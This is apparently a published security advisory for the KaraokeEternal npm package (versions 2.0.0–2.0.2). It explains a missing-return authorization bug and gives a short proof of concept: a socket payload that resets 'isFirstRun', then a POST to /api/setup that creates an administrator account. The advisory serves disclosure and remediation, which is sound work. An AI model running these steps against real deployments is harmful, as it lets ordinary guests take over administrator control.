---
title: Privilege escalation to administrator via unauthorized preference changes
summary: Any signed-in user, even a party guest, can flip KaraokeEternal back into first-run setup and make themselves an admin.
ghsa: GHSA-3hx5-3v2j-6wwx
repo: bhj/KaraokeEternal
severity: high
cwes: [CWE-269, CWE-862]
ecosystem: npm
packages:
  - { name: karaoke-eternal, affected: '>= 2.0.0, <= 2.0.2', patched: 2.1.0 }
fixes:
  - https://github.com/bhj/KaraokeEternal/commit/48a62eb0cf957641c06d2a13c291e3f2bdb77580
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: bhj, role: remediation_developer }
timeline:
  - { date: 2026-10-31, event: reported }
  - { date: 2026-11-04, event: patched }
  - { date: 2026-11-04, event: released, note: 2.1.0 }
  - { date: 2026-11-04, event: published }
links:
  - { label: 2.1.0 release notes, url: 'https://github.com/bhj/KaraokeEternal/releases/tag/v2.1.0' }
---

## Summary

The `PREFS_SET` and `PREFS_PATH_SET_PRIORITY` WebSocket handlers reject non-admin callers but never `return` after sending the rejection, so the privileged database write runs for every authenticated user regardless of role. Because `PREFS_SET` writes any preference key, a non-admin can set `isFirstRun` back to `true`, which re-opens the one-time `/api/setup` endpoint and lets anyone create a new administrator account.

## Proof of concept

The handler as shipped in `build/server/Prefs/socket.js` (source `server/Prefs/socket.ts`):

```
[PREFS_SET]: (sock, { payload }, acknowledge) => {
  if (!sock.user.isAdmin) {
    acknowledge({ type: PREFS_SET + _ERROR, error: 'Unauthorized' })
  }                               // no return
  Prefs.set(payload.key, payload.data)  // runs for any authenticated user
  ...
}
```

Any authenticated non-admin (a `guest` or `standard` user who joined a room) opens the app socket and emits one action:

```
socket.emit('action', { type: 'server/PREFS_SET', payload: { key: 'isFirstRun', data: true } })
```

`Prefs.set` runs `REPLACE INTO prefs (key, data) VALUES ('isFirstRun', 'true')` and `Prefs.get` reads it back as a boolean. The setup route then checks only that flag, with no auth on the request itself (`server/User/router.ts`):

```
router.post('/setup', async (ctx) => {
  const prefs = Prefs.get()
  if (prefs.isFirstRun !== true) ctx.throw(403)
  const userId = await User.create({ ...ctx.request.body }, 'admin')
})
```

```
POST /api/setup  { "username": "attacker", "password": "attacker-pw", "name": "x" }
```

The response sets an admin session cookie, so the caller is now a full administrator alongside the existing one.

## Impact

Any account above the login boundary, including a `guest` created to join a party room, gains full administrator control: media paths, library scanning and every user account. Rooms and the guest/standard/admin split are the product's whole access model, so this removes it. Adding a `return` after each unauthorized `acknowledge(...)` closes it.
